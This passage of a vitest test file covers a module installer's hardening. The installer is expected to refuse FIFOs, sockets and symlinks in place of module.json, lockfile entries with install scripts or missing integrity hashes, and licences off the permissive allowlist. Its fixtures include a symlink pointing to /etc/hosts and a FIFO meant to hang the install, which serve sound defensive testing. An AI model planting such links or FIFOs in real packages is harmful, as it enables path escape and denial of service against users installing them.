// Installing a module (docs/plans/extension-modules.md R1, R2, R4, R26, R28; A4, A23, A26, A34): every refusal names
// what it refuses, word for word, and leaves ASHA_HOME/modules/ as it was; the archive's checks in R28's order; the
// staged copy; the promotion, the upgrade's operations in A34's order, and the repair of what a killed install left,
// before anything else. Every test compares whole what each double recorded — the progress, the warnings, the
// summaries the user was asked to confirm, the log, the VM's calls, each path the git-tree check was asked about, the
// staging hook's calls and the archive's reads — and the modules tree.

import { execFileSync } from 'node:child_process';
import { constants } from 'node:fs';
import {
  chmod,
  mkdir,
  mkdtemp,
  open,
  readdir,
  readFile,
  rename,
  rm,
  stat,
  symlink,
  truncate,
  writeFile,
} from 'node:fs/promises';
import { createServer, type Server } from 'node:net';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';

import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

// The installer's file-system and random calls go through this seam; every call a test has not armed is the real one,
// and the tests' own fixtures go through it alike. While `dir` names a modules directory, every rename and removal
// under it, and every fsync of it, is recorded in `ops` in order, named relative to it ('.' for itself): the
// operations A34 has a test record. `fail` makes the next call of one function on one path reject with the error
// given, once: an error no fixture can make, for the installer's fail-loudly rethrows (PRINCIPLES §11). `beforeRead`
// runs once before readFile reads a path: a file changed between the files check and the content check. `beforeOpen`
// runs once before open opens a path: a file swapped between its lstat and its open. `lstatAs` makes the next lstat of
// one path answer with the mode given, once: a block device, which an ordinary user cannot make. `random` hands randomBytes its next bytes, so a staging or replaced directory's name is a literal. While `watch`
// names a path, every open of it (with its flags), every read of a descriptor so opened (the length asked, the
// position and the bytes it yielded), and every readFile of it, is recorded in `touched` in order: whether, and how
// much of, module.json or an archive was read.
const seam = vi.hoisted(() => ({
  dir: undefined as string | undefined,
  ops: [] as string[][],
  fail: new Map<string, Error>(),
  beforeRead: new Map<string, () => Promise<void>>(),
  beforeOpen: new Map<string, () => Promise<void>>(),
  lstatAs: new Map<string, number>(),
  random: [] as Buffer[],
  watch: undefined as string | undefined,
  touched: [] as unknown[][],
}));

vi.mock('node:fs/promises', async (importOriginal) => {
  const real = await importOriginal<typeof import('node:fs/promises')>();
  const nodePath = await import('node:path');
  const under = (path: unknown): string | undefined => {
    if (seam.dir === undefined) return undefined;
    const name = nodePath.relative(seam.dir, String(path));
    if (name.startsWith('..') || nodePath.isAbsolute(name)) return undefined;
    return name === '' ? '.' : name;
  };
  const armed = (fn: string, path: unknown): Promise<void> => {
    const key = `${fn} ${String(path)}`;
    const error = seam.fail.get(key);
    if (error === undefined) return Promise.resolve();
    seam.fail.delete(key);
    return Promise.reject(error);
  };
  const failing = <F>(fn: string, call: F): F =>
    (async (path: unknown, ...rest: unknown[]) => {
      await armed(fn, path);
      return (call as (...args: unknown[]) => Promise<unknown>)(path, ...rest);
    }) as unknown as F;
  const rename: typeof real.rename = async (from, to) => {
    const name = under(from);
    if (name !== undefined) seam.ops.push(['rename', name, under(to) ?? String(to)]);
    await armed('rename', from);
    await real.rename(from, to);
  };
  const rm: typeof real.rm = (path, options) => {
    const name = under(path);
    if (name !== undefined) seam.ops.push(['rm', name]);
    return real.rm(path, options);
  };
  const watched = (path: unknown): boolean => seam.watch !== undefined && String(path) === seam.watch;
  const open: typeof real.open = async (path, flags, mode) => {
    if (watched(path)) seam.touched.push(['open', flags]);
    await armed('open', path);
    const hook = seam.beforeOpen.get(String(path));
    if (hook !== undefined) {
      seam.beforeOpen.delete(String(path));
      await hook();
    }
    const handle = await real.open(path, flags, mode);
    if (under(path) === '.') {
      const sync = handle.sync.bind(handle);
      handle.sync = () => {
        seam.ops.push(['fsync', '.']);
        return sync();
      };
    }
    if (watched(path)) {
      const read = handle.read.bind(handle) as (...args: unknown[]) => Promise<{ bytesRead: number }>;
      handle.read = (async (...args: unknown[]) => {
        const result = await read(...args);
        seam.touched.push(['read', args[2], args[3], result.bytesRead]);
        return result;
      }) as typeof handle.read;
      const readWhole = handle.readFile.bind(handle);
      handle.readFile = ((...args: Parameters<typeof readWhole>) => {
        seam.touched.push(['readFile']);
        return readWhole(...args);
      }) as typeof handle.readFile;
    }
    return handle;
  };
  const lstat = (async (path: unknown, ...rest: unknown[]) => {
    await armed('lstat', path);
    const stats = await (real.lstat as (...args: unknown[]) => Promise<object>)(path, ...rest);
    const mode = seam.lstatAs.get(String(path));
    if (mode === undefined) return stats;
    seam.lstatAs.delete(String(path));
    // The real answer for the path, but for its mode: Stats reads what a file is from `mode` alone.
    return Object.assign(Object.create(Object.getPrototypeOf(stats) as object) as object, stats, { mode });
  }) as unknown as typeof real.lstat;
  const readFile = (async (path: unknown, ...rest: unknown[]) => {
    if (watched(path)) seam.touched.push(['readFile']);
    await armed('readFile', path);
    const hook = seam.beforeRead.get(String(path));
    if (hook !== undefined) {
      seam.beforeRead.delete(String(path));
      await hook();
    }
    return (real.readFile as (...args: unknown[]) => Promise<unknown>)(path, ...rest);
  }) as unknown as typeof real.readFile;
  return {
    ...real,
    rename,
    rm,
    open,
    readFile,
    lstat,
    readdir: failing('readdir', real.readdir),
  };
});

vi.mock('node:crypto', async (importOriginal) => {
  const real = await importOriginal<typeof import('node:crypto')>();
  const randomBytes = (size: number): Buffer => {
    const next = seam.random.shift();
    if (next === undefined) return real.randomBytes(size);
    if (next.length !== size) throw new Error(`randomBytes(${String(size)}) was handed ${String(next.length)} bytes`);
    return next;
  };
  return { ...real, randomBytes };
});

import { ManifestInvalid, parseModuleManifest, type ModuleManifest } from '../../src/shared/modules.js';
import {
  InstallRefused,
  dockerfileProblem,
  installSummary,
  removeModuleDirectory,
  insideGitTree,
  installModule,
  readHandle,
  repairLeftovers,
  type InstallProps,
  type Installed,
} from '../../src/daemon/modules/install.js';
import { present } from '../../src/shared/assert-present.js';
import { byCodeUnit } from '../../src/shared/order.js';
import { PERMISSIVE_LICENCES } from '../../src/shared/modules.js';
import { RecordingLogger, type LogEntry } from '../helpers/fakes.js';
import { listenAt } from '../helpers/unix-socket.js';
import {
  PLUGIN_DOCKERFILE,
  pluginManifest,
  providerManifest,
  PROVIDER_MODEL,
  sha256,
  toolModuleManifest,
  writeModuleDir,
} from '../helpers/modules.js';

beforeEach(() => {
  seam.dir = undefined;
  seam.ops = [];
  seam.fail.clear();
  seam.beforeRead.clear();
  seam.beforeOpen.clear();
  seam.lstatAs.clear();
  seam.random = [];
  seam.watch = undefined;
  seam.touched = [];
});

afterEach(() => {
  // A failure, a hook, an answer or random bytes a test armed and the installer never reached would prove nothing.
  expect({
    fail: [...seam.fail.keys()],
    beforeRead: [...seam.beforeRead.keys()],
    beforeOpen: [...seam.beforeOpen.keys()],
    lstatAs: [...seam.lstatAs.keys()],
    random: seam.random,
  }).toEqual({ fail: [], beforeRead: [], beforeOpen: [], lstatAs: [], random: [] });
});

const LOCK = '{"lockfileVersion":3,"packages":{"":{}}}\n';
const ENTRY = 'export async function call() { return { ok: true, result: 1 }; }\n';
/** The fixture's entry with a line added after its manifest was written. */
const CHANGED_ENTRY = `${ENTRY}// changed\n`;
type ToolModuleManifest = Extract<ModuleManifest, { kind: 'ToolModule' }>;
type CommandToolManifest = Extract<ModuleManifest, { kind: 'CommandTool' }>;
/** R26's allowlist, exactly: "MIT, ISC, Apache-2.0, BSD-2-Clause, BSD-3-Clause and 0BSD". */
const R26_LICENCES = ['MIT', 'ISC', 'Apache-2.0', 'BSD-2-Clause', 'BSD-3-Clause', '0BSD'];
const OFF_ALLOWLIST =
  '✗ module fixture_tool: a licence is off the permissive allowlist (MIT, ISC, Apache-2.0, BSD-2-Clause, BSD-3-Clause, 0BSD)';
const DEPENDENCY_X = { 'node_modules/x': { id: 'MIT', url: 'https://x.test/l', read: '2026-10-01', version: '1.0.0' } };
const LOCK_X = JSON.stringify({
  lockfileVersion: 3,
  packages: { '': {}, 'node_modules/x': { version: '1.0.0', integrity: 'sha512-x' } },
});
/** The names a staging and a replaced directory get from the bytes a test hands randomBytes. */
const STAGING_BYTES = Buffer.from('0123456789abcdef', 'hex');
const STAGING = '.staging-0123456789abcdef';
const REPLACED_BYTES = Buffer.from('a1b2c3d4e5f6', 'hex');
const ENOENT_ERROR = { errno: -2, code: 'ENOENT' };
/** An error no fixture can make the file system return, armed on one call. */
const eio = (what: string): Error =>
  Object.assign(new Error(`EIO: i/o error, ${what} (armed by the test)`), { code: 'EIO' });

/** The summary R26 prints for the fixture ToolModule, line by line. */
function toolSummary(version = '1.0.0'): string {
  return [
    `module fixture_tool ${version} (ToolModule)`,
    '  hosts:   none (it reaches no network)',
    '  secrets: none',
    '  cost:    free',
    '  tool fixture_tool/lookup [no class], at most 5000 ms:',
    '    Look a word up.',
    '    - word: The word',
    '',
  ].join('\n');
}

/** The summary R26 prints for the fixture command plugin, line by line: what it runs, and each command as a tool. */
function pluginSummary(version = '1.0.0', approver = 'the owner', executable = '1.0.0'): string {
  return [
    `module fixture_cli ${version} (CommandTool)`,
    '  hosts:   api.pipeline.example',
    '  secrets: PIPELINE_KEY',
    `  cost:    external-unmetered, approved by ${approver} on 2026-10-01 up to $5 a month`,
    `  runs:    fixture-cli ${executable} (Apache-2.0; its bundled components are not assessed)`,
    '  tool fixture_cli/get_state [egress], at most 30000 ms:',
    "    Read a pipeline's state.",
    '    - name: The pipeline',
    '  tool fixture_cli/retry_stage [egress, consequential], at most 30000 ms:',
    '    Retry a pipeline stage.',
    '    - name: The pipeline',
    '    - stage: The stage; one of "build", "deploy"',
    '',
  ].join('\n');
}

const TOOL_TREE = [
  'fixture_tool',
  'fixture_tool/index.mjs',
  'fixture_tool/module.json',
  'fixture_tool/package-lock.json',
];
const cliTree = (arch: string): string[] => [
  'fixture_cli',
  'fixture_cli/.asha-install.json',
  'fixture_cli/Dockerfile',
  `fixture_cli/cli-${arch}.tar`,
  'fixture_cli/module.json',
];
const installedEntry = (module: string, kind: string, version = '1.0.0'): LogEntry => ({
  level: 'info',
  event: 'module.installed',
  fields: { module, version, kind },
});
const upgradedEntry = (module: string, kind: string, version: string): LogEntry => ({
  level: 'info',
  event: 'module.installed',
  fields: { module, version, kind, upgraded: true },
});

interface Run {
  readonly home: string;
  readonly modulesDir: string;
  readonly logger: RecordingLogger;
  readonly out: { progress: string[]; warn: string[]; summaries: string[] };
  readonly vm: { arch: string; state: 'ready' | 'started' | 'installed'; calls: string[] };
  /** Each path the git-tree check (R28 (3)) was asked about, in order. */
  readonly git: string[];
  /** Each call of the hook between the checks and the staging copy (A34). */
  readonly hooks: string[];
  /** Each read of the archive's descriptor: the length asked, the position, and the bytes it yielded. */
  readonly reads: [number, number, number][];
}

async function home(): Promise<Run> {
  const h = await mkdtemp(join(tmpdir(), 'asha-install-home-'));
  return again({ home: h, modulesDir: join(h, 'modules') });
}

/** A run of the same home, with fresh doubles: what a second `--install-module` records. */
function again(run: Pick<Run, 'home' | 'modulesDir'>): Run {
  return {
    home: run.home,
    modulesDir: run.modulesDir,
    logger: new RecordingLogger(),
    out: { progress: [], warn: [], summaries: [] },
    vm: { arch: 'aarch64', state: 'ready', calls: [] },
    git: [],
    hooks: [],
    reads: [],
  };
}

/**
 * The install's props for `run`. The git-tree check and the staging hook a test passes in `extra` are each wrapped, so
 * every call of either is recorded alike: the check answers false unless the test gives its own answer.
 */
function props(run: Run, source: string, extra: Partial<InstallProps> = {}): InstallProps {
  const { insideGitTree: answer, beforeStaging: hook, ...rest } = extra;
  return {
    source,
    archive: undefined,
    root: run.home,
    home: run.home,
    modulesDir: run.modulesDir,
    logger: run.logger,
    vm: {
      ensureRunning: () => {
        run.vm.calls.push('ensureRunning');
        return Promise.resolve(run.vm.state);
      },
      vmArchitecture: () => {
        run.vm.calls.push('uname -m');
        return Promise.resolve(run.vm.arch);
      },
    },
    insideGitTree: (path) => {
      run.git.push(path);
      return answer === undefined ? Promise.resolve(false) : answer(path);
    },
    beforeStaging: async () => {
      run.hooks.push('beforeStaging');
      await hook?.();
    },
    readArchive: async (handle, buffer, length, position) => {
      const n = await readHandle(handle, buffer, length, position);
      run.reads.push([length, position, n]);
      return n;
    },
    io: {
      progress: (l) => run.out.progress.push(l),
      warn: (l) => run.out.warn.push(l),
      confirm: (summary) => {
        run.out.summaries.push(summary);
        return Promise.resolve(true);
      },
    },
    ...rest,
  };
}

/** What ASHA_HOME/modules/ holds, recursively: nothing must change on a refusal. */
async function modulesTree(run: Pick<Run, 'modulesDir'>): Promise<string[]> {
  try {
    return (await readdir(run.modulesDir, { recursive: true })).sort(byCodeUnit);
  } catch (error) {
    if ((error as NodeJS.ErrnoException).code === 'ENOENT') return [];
    throw error;
  }
}

interface Recorded {
  readonly progress: readonly string[];
  readonly warn: readonly string[];
  readonly summaries: readonly string[];
  readonly log: readonly LogEntry[];
  readonly vm: readonly string[];
  readonly git: readonly string[];
  readonly hooks: readonly string[];
  readonly reads: readonly (readonly [number, number, number])[];
  readonly tree: readonly string[];
}

/** Everything a run's doubles recorded, and what its modules directory holds, to be compared whole. */
async function recorded(run: Run): Promise<Recorded> {
  return {
    progress: run.out.progress,
    warn: run.out.warn,
    summaries: run.out.summaries,
    log: run.logger.entries,
    vm: run.vm.calls,
    git: run.git,
    hooks: run.hooks,
    reads: run.reads,
    tree: await modulesTree(run),
  };
}

/** What an install refused before the VM is reached records: nothing at all. */
const NOTHING: Recorded = {
  progress: [],
  warn: [],
  summaries: [],
  log: [],
  vm: [],
  git: [],
  hooks: [],
  reads: [],
  tree: [],
};
/** What a command plugin's install records once colima is up and the VM's architecture read (R28), and no more. */
const VM_CHECKED: Recorded = {
  ...NOTHING,
  progress: ['› container_runtime: ready\n'],
  vm: ['ensureRunning', 'uname -m'],
};
/** What it records once past R28's check (3) as well: ASHA_HOME asked about, once, and no other path. */
const homeChecked = (run: Pick<Run, 'home'>): Recorded => ({ ...VM_CHECKED, git: [run.home] });
/** The staging hook's calls once an install reaches its staging copy: one. */
const STAGED = ['beforeStaging'];
/** How the installer opens module.json and an archive: once, without following a link or waiting on a FIFO's writer. */
const OPENED = ['open', constants.O_RDONLY | constants.O_NOFOLLOW | constants.O_NONBLOCK];

/**
 * The permission bits of ASHA_HOME/modules/ ('.') and of everything under it, by path. R28: the staging directory —
 * the installed `<id>/` once renamed — is made 0700, and every file in it is written 0600.
 */
async function modes(run: Pick<Run, 'modulesDir'>): Promise<Record<string, number>> {
  const found: Record<string, number> = { '.': (await stat(run.modulesDir)).mode & 0o777 };
  for (const path of await modulesTree(run)) found[path] = (await stat(join(run.modulesDir, path))).mode & 0o777;
  return found;
}

/** What installModule returns for the module at `source`: the manifest its module.json parses to, and its directory. */
async function installedFrom(run: Run, source: string, upgraded = false): Promise<Installed> {
  const file = join(source, 'module.json');
  const manifest = parseModuleManifest(JSON.parse(await readFile(file, 'utf8')), file);
  return { manifest, dir: join(run.modulesDir, manifest.id), upgraded };
}

/** The platform's own message for JSON.parse of `text`, which a refusal quotes as it is. */
function jsonError(text: string): string {
  try {
    JSON.parse(text);
  } catch (error) {
    return (error as Error).message;
  }
  throw new Error(`${text} parsed as JSON`);
}

/** A Unix socket bound at `path`, as a file the installer must refuse. */
async function listening(path: string): Promise<Server> {
  const server = createServer();
  await new Promise<void>((resolve, reject) => {
    server.once('error', reject);
    server.listen(path, resolve);
  });
  return server;
}

async function closed(server: Server): Promise<void> {
  await new Promise<void>((resolve, reject) => {
    server.close((error) => {
      if (error === undefined) resolve();
      else reject(error);
    });
  });
}

/** A new git working tree's `modules/` folder: a source inside one, as a module in this repository's modules/ is (A23). */
async function inGitTree(): Promise<string> {
  const repo = await mkdtemp(join(tmpdir(), 'asha-install-repo-'));
  execFileSync('git', ['init', '-q', repo]);
  await mkdir(join(repo, 'modules'));
  return join(repo, 'modules');
}

async function jsModule(
  manifest: Record<string, unknown> = toolModuleManifest(),
  files: Record<string, string> = { 'index.mjs': ENTRY, 'package-lock.json': LOCK },
): Promise<string> {
  return writeModuleDir(manifest, files);
}

describe('a JavaScript module (R1, R2, R4, A4)', () => {
  let run: Run;
  beforeEach(async () => {
    run = await home();
  });

  it('installs a valid module by one rename of a staging directory, printing the summary first', async () => {
    const source = await jsModule();
    const manifest = join(source, 'module.json');
    const base = props(run, source);
    const treesAtSummary: string[][] = [];
    seam.dir = run.modulesDir;
    seam.random.push(STAGING_BYTES);
    seam.watch = manifest;
    const installed = await installModule({
      ...base,
      io: {
        ...base.io,
        confirm: async (summary) => {
          treesAtSummary.push(await modulesTree(run));
          return base.io.confirm(summary);
        },
      },
    });
    // module.json opened once and read once, all of it: the bytes summarised are the bytes installed (B-7).
    const size = (await stat(manifest)).size;
    expect(seam.touched).toEqual([OPENED, ['read', size, 0, size]]);
    seam.watch = undefined;
    expect(installed).toEqual(await installedFrom(run, source));
    expect(seam.ops).toEqual([
      ['rename', STAGING, 'fixture_tool'],
      ['fsync', '.'],
    ]);
    // Nothing was written under ASHA_HOME/modules/ while the user read the summary.
    expect(treesAtSummary).toEqual([[]]);
    expect(await readFile(join(run.modulesDir, 'fixture_tool', 'index.mjs'), 'utf8')).toBe(ENTRY);
    // R28: ASHA_HOME/modules/ and the staging directory made 0700, each file written 0600.
    expect(await modes(run)).toEqual({
      '.': 0o700,
      fixture_tool: 0o700,
      'fixture_tool/index.mjs': 0o600,
      'fixture_tool/module.json': 0o600,
      'fixture_tool/package-lock.json': 0o600,
    });
    // A JavaScript module needs no VM to be checked (its image is built after, by the command), and is never asked
    // about a git tree: that check is a command plugin's archive's (R28 (3)).
    expect(await recorded(run)).toEqual({
      ...NOTHING,
      summaries: [toolSummary()],
      log: [installedEntry('fixture_tool', 'ToolModule')],
      hooks: STAGED,
      tree: TOOL_TREE,
    });
  });

  // The cleanup review's R1-DESIGN-012: module.json was read (readFile, whose open waits for a FIFO's writer) before
  // any check of what it is, so a FIFO there held the install, and the daemon.lock its caller holds, forever. A34's
  // evidence that it never blocks is that the test's own timeout is never reached; and it is never opened at all.
  it('refuses a module.json that is a FIFO at once, naming it, with nothing summarised or written (cleanup review R1-DESIGN-012)', async () => {
    const source = await jsModule();
    const manifest = join(source, 'module.json');
    await rm(manifest);
    execFileSync('mkfifo', [manifest]);
    seam.watch = manifest;
    await expect(installModule(props(run, source))).rejects.toStrictEqual(
      new InstallRefused(`✗ ${manifest}: it is a FIFO, not a regular file`),
    );
    expect(seam.touched).toEqual([]);
    expect(await recorded(run)).toEqual(NOTHING);
  }, 10_000);

  // What the installer did with module.json before refusing it: refused by its lstat, nothing; by its descriptor's
  // fstat, one open and no read.
  const manifestCases: [
    string,
    (manifest: string) => Promise<void>,
    (manifest: string, source: string) => string,
    unknown[][],
  ][] = [
    ['missing', (manifest) => rm(manifest), (_manifest, source) => `✗ ${source} holds no module.json`, []],
    [
      'a symbolic link to a valid manifest outside the directory',
      async (manifest) => {
        const real = join(manifest, '..', '..', 'real-module.json');
        await rename(manifest, real);
        await symlink(real, manifest);
      },
      (manifest) => `✗ ${manifest}: it is a symbolic link, not a regular file`,
      [],
    ],
    [
      'a directory',
      async (manifest) => {
        await rm(manifest);
        await mkdir(manifest);
      },
      (manifest) => `✗ ${manifest}: it is a directory, not a regular file`,
      [],
    ],
    [
      'a sparse file of 16 MiB + 1 byte',
      (manifest) => truncate(manifest, 16 * 1024 * 1024 + 1),
      (manifest) => `✗ ${manifest}: it is 16777217 bytes, over the cap of 16777216 bytes (16 MiB)`,
      [OPENED],
    ],
  ];
  for (const [name, setup, message, touched] of manifestCases) {
    it(`refuses a module.json that is ${name} before reading it, naming it (cleanup review R1-DESIGN-012)`, async () => {
      const source = await jsModule();
      const manifest = join(source, 'module.json');
      await setup(manifest);
      seam.watch = manifest;
      await expect(installModule(props(run, source))).rejects.toStrictEqual(
        new InstallRefused(message(manifest, source)),
      );
      expect(seam.touched).toEqual(touched);
      expect(await recorded(run)).toEqual(NOTHING);
    });
  }

  // The cap is the most module.json may hold: a file of exactly 16 MiB passes it, and is read once, whole — here as
  // 16 MiB of zero bytes, which do not read as JSON.
  it('reads a module.json of exactly 16 MiB, once and whole, refusing it as not JSON (cleanup review R1-DESIGN-012)', async () => {
    const source = await jsModule();
    const manifest = join(source, 'module.json');
    await truncate(manifest, 0);
    await truncate(manifest, 16 * 1024 * 1024);
    seam.watch = manifest;
    await expect(installModule(props(run, source))).rejects.toStrictEqual(
      new InstallRefused(`✗ ${manifest} does not read as JSON: ${jsonError('\u0000'.repeat(16 * 1024 * 1024))}`),
    );
    expect(seam.touched).toEqual([OPENED, ['read', 16 * 1024 * 1024, 0, 16 * 1024 * 1024]]);
    expect(await recorded(run)).toEqual(NOTHING);
  });

  // Opening a socket fails before fstat could see it: ENXIO on Linux, and on macOS EOPNOTSUPP, errno 102, which libuv
  // does not name ("Unknown system error -102"), so the installer knew it by name on neither and threw that error.
  it('refuses a module.json that is a socket before reading it, naming it', async () => {
    const made = await jsModule();
    // A socket's path is at most 103 bytes (macOS's sun_path), and the run's temporary folder is long: the module is
    // moved to a short folder to bind one (its name is not checked: the install reads the id from module.json).
    const source = join(await mkdtemp(join(tmpdir(), 'm-')), 's');
    await rename(made, source);
    const manifest = join(source, 'module.json');
    await rm(manifest);
    const server = await listening(manifest);
    seam.watch = manifest;
    try {
      await expect(installModule(props(run, source))).rejects.toStrictEqual(
        new InstallRefused(`✗ ${manifest}: it is a socket, not a regular file`),
      );
    } finally {
      await closed(server);
    }
    expect(seam.touched).toEqual([]);
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('refuses a path= that names a file, as holding no module.json (cleanup review R1-DESIGN-012)', async () => {
    const file = join(await jsModule(), 'index.mjs');
    await expect(installModule(props(run, file))).rejects.toStrictEqual(
      new InstallRefused(`✗ ${file} holds no module.json`),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('rethrows an error opening module.json other than its absence as it is, before anything else (PRINCIPLES §11)', async () => {
    const source = await jsModule();
    const error = eio('open module.json');
    seam.fail.set(`open ${join(source, 'module.json')}`, error);
    await expect(installModule(props(run, source))).rejects.toBe(error);
    expect(await recorded(run)).toEqual(NOTHING);
  });

  const cases: [string, () => Promise<string>, string][] = [
    [
      'a lockfile entry without integrity',
      () =>
        jsModule(
          toolModuleManifest({
            dependencies: {
              'node_modules/left-pad': { id: 'MIT', url: 'https://x.test/l', read: '2026-10-01', version: '1.0.0' },
            },
          }),
          {
            'index.mjs': ENTRY,
            'package-lock.json': JSON.stringify({
              lockfileVersion: 3,
              packages: { '': {}, 'node_modules/left-pad': { version: '1.0.0' } },
            }),
          },
        ),
      '✗ module fixture_tool: the package node_modules/left-pad has no integrity hash in package-lock.json',
    ],
    [
      'a lockfile entry with hasInstallScript',
      () =>
        jsModule(
          toolModuleManifest({
            dependencies: {
              'node_modules/left-pad': { id: 'MIT', url: 'https://x.test/l', read: '2026-10-01', version: '1.0.0' },
            },
          }),
          {
            'index.mjs': ENTRY,
            'package-lock.json': JSON.stringify({
              lockfileVersion: 3,
              packages: {
                '': {},
                'node_modules/left-pad': { version: '1.0.0', integrity: 'sha512-x', hasInstallScript: true },
              },
            }),
          },
        ),
      '✗ module fixture_tool: the package node_modules/left-pad has an install script (hasInstallScript), which a module may not carry',
    ],
    [
      'a dependency with no licence entry',
      () =>
        jsModule(toolModuleManifest(), {
          'index.mjs': ENTRY,
          'package-lock.json': JSON.stringify({
            lockfileVersion: 3,
            packages: { '': {}, 'node_modules/left-pad': { version: '1.0.0', integrity: 'sha512-x' } },
          }),
        }),
      "✗ module fixture_tool: the package node_modules/left-pad has no licence entry in module.json's dependencies",
    ],
    [
      "a node_modules/x/package.json whose license differs from the manifest's",
      () =>
        jsModule(toolModuleManifest({ dependencies: DEPENDENCY_X }), {
          'index.mjs': ENTRY,
          'package-lock.json': LOCK_X,
          'node_modules/x/package.json': JSON.stringify({ name: 'x', license: 'GPL-3.0-only' }),
        }),
      '✗ module fixture_tool: node_modules/x/package.json says its licence is "GPL-3.0-only", and module.json says MIT',
    ],
    [
      'a module licence off the allowlist (GPL-3.0-only)',
      () =>
        jsModule(toolModuleManifest({ licence: { id: 'GPL-3.0-only', url: 'https://x.test/l', read: '2026-10-01' } })),
      `${OFF_ALLOWLIST}: the module fixture_tool: GPL-3.0-only`,
    ],
    [
      'a dependency licence off the allowlist (LGPL-2.1-only)',
      () =>
        jsModule(
          toolModuleManifest({
            dependencies: {
              'node_modules/x': { id: 'LGPL-2.1-only', url: 'https://x.test/l', read: '2026-10-01', version: '1.0.0' },
            },
          }),
          { 'index.mjs': ENTRY, 'package-lock.json': LOCK_X },
        ),
      `${OFF_ALLOWLIST}: node_modules/x: LGPL-2.1-only`,
    ],
  ];
  for (const [name, make, message] of cases) {
    it(`refuses ${name}, naming it, and writes nothing`, async () => {
      await expect(installModule(props(run, await make()))).rejects.toStrictEqual(new InstallRefused(message));
      expect(await recorded(run)).toEqual(NOTHING);
    });
  }

  // A23: the same module from a directory inside a git working tree (as a module in this repository's modules/ is)
  // and from a temporary directory outside any: identical checks and outcomes, each refusal reproduced for both.
  const where = {
    outside: async () => mkdtemp(join(tmpdir(), 'asha-install-src-')),
    'inside a git working tree': inGitTree,
  };
  it('installs the same module alike from inside a git working tree and from outside: one summary, one tree (A23)', async () => {
    const outcomes: unknown[] = [];
    for (const [name, parent] of Object.entries(where)) {
      const r = await home();
      const source = await writeModuleDir(
        toolModuleManifest(),
        { 'index.mjs': ENTRY, 'package-lock.json': LOCK },
        await parent(),
      );
      expect([name, await insideGitTree(source)]).toEqual([name, name !== 'outside']);
      expect(await installModule(props(r, source, { insideGitTree }))).toEqual(await installedFrom(r, source));
      outcomes.push(await recorded(r));
    }
    // Neither install asked the git-tree check anything: it is a command plugin's archive's (R28 (3)).
    const installed = {
      ...NOTHING,
      summaries: [toolSummary()],
      log: [installedEntry('fixture_tool', 'ToolModule')],
      hooks: STAGED,
      tree: TOOL_TREE,
    };
    expect(outcomes).toEqual([installed, installed]);
  });
  for (const [name, make, message] of cases) {
    it(`refuses ${name} alike from inside a git working tree and from outside (A23)`, async () => {
      const outcomes: unknown[] = [];
      for (const parent of Object.values(where)) {
        const r = await home();
        const made = await make();
        // The case's module, moved under the source's parent.
        const source = join(await parent(), 'fixture_tool');
        await rename(made, source);
        await expect(installModule(props(r, source, { insideGitTree }))).rejects.toStrictEqual(
          new InstallRefused(message),
        );
        outcomes.push(await recorded(r));
      }
      expect(outcomes).toEqual([NOTHING, NOTHING]);
    });
  }
  it('refuses a changed file, an unlisted file and a symbolic link alike from inside a git working tree and from outside (A23)', async () => {
    const outcomes: unknown[] = [];
    for (const parent of Object.values(where)) {
      const r = await home();
      // What each install ended with: its refusal, or what it returned had it installed.
      const ended: unknown[] = [];
      const attempt = async (source: string): Promise<void> => {
        ended.push(await installModule(props(r, source, { insideGitTree })).catch((error: unknown) => error));
      };
      const changed = await writeModuleDir(
        toolModuleManifest(),
        { 'index.mjs': ENTRY, 'package-lock.json': LOCK },
        await parent(),
      );
      await writeFile(join(changed, 'index.mjs'), CHANGED_ENTRY);
      await attempt(changed);
      const extra = await writeModuleDir(
        toolModuleManifest(),
        { 'index.mjs': ENTRY, 'package-lock.json': LOCK },
        await parent(),
      );
      await writeFile(join(extra, 'extra.mjs'), 'x');
      await attempt(extra);
      const linked = await writeModuleDir(
        toolModuleManifest(),
        { 'index.mjs': ENTRY, 'package-lock.json': LOCK },
        await parent(),
      );
      await symlink('/etc/hosts', join(linked, 'hosts'));
      await attempt(linked);
      outcomes.push({ ended, recorded: await recorded(r) });
    }
    const refused = {
      ended: [
        new InstallRefused(
          `✗ module fixture_tool: index.mjs has sha256 ${sha256(CHANGED_ENTRY)}, and its manifest says ${sha256(ENTRY)}`,
        ),
        new InstallRefused("✗ module fixture_tool: extra.mjs is in its directory and not in its manifest's files"),
        new InstallRefused('✗ hosts in the module directory is a symbolic link: a module holds only regular files'),
      ],
      recorded: NOTHING,
    };
    expect(outcomes).toStrictEqual([refused, refused]);
  });

  it('refuses a file whose sha256 differs, and a file not in the manifest, naming the file', async () => {
    const source = await jsModule();
    await writeFile(join(source, 'index.mjs'), CHANGED_ENTRY);
    await expect(installModule(props(run, source))).rejects.toStrictEqual(
      new InstallRefused(
        `✗ module fixture_tool: index.mjs has sha256 ${sha256(CHANGED_ENTRY)}, and its manifest says ${sha256(ENTRY)}`,
      ),
    );
    const other = await jsModule();
    await writeFile(join(other, 'extra.mjs'), 'x');
    await expect(installModule(props(run, other))).rejects.toStrictEqual(
      new InstallRefused("✗ module fixture_tool: extra.mjs is in its directory and not in its manifest's files"),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('refuses a symbolic link in the module directory', async () => {
    const source = await jsModule();
    await symlink('/etc/hosts', join(source, 'hosts'));
    await expect(installModule(props(run, source))).rejects.toStrictEqual(
      new InstallRefused('✗ hosts in the module directory is a symbolic link: a module holds only regular files'),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('installs a module with a dependency whose lockfile entry, licence entry and package.json licence agree, with its node_modules (R1, R4)', async () => {
    const packageJson = JSON.stringify({ name: 'x', license: 'MIT' });
    const source = await jsModule(toolModuleManifest({ dependencies: DEPENDENCY_X }), {
      'index.mjs': ENTRY,
      'package-lock.json': LOCK_X,
      'node_modules/x/package.json': packageJson,
    });
    expect(await installModule(props(run, source))).toEqual(await installedFrom(run, source));
    expect(await readFile(join(run.modulesDir, 'fixture_tool', 'node_modules', 'x', 'package.json'), 'utf8')).toBe(
      packageJson,
    );
    expect(await recorded(run)).toEqual({
      ...NOTHING,
      summaries: [toolSummary()],
      log: [installedEntry('fixture_tool', 'ToolModule')],
      hooks: STAGED,
      tree: [
        'fixture_tool',
        'fixture_tool/index.mjs',
        'fixture_tool/module.json',
        'fixture_tool/node_modules',
        'fixture_tool/node_modules/x',
        'fixture_tool/node_modules/x/package.json',
        'fixture_tool/package-lock.json',
      ],
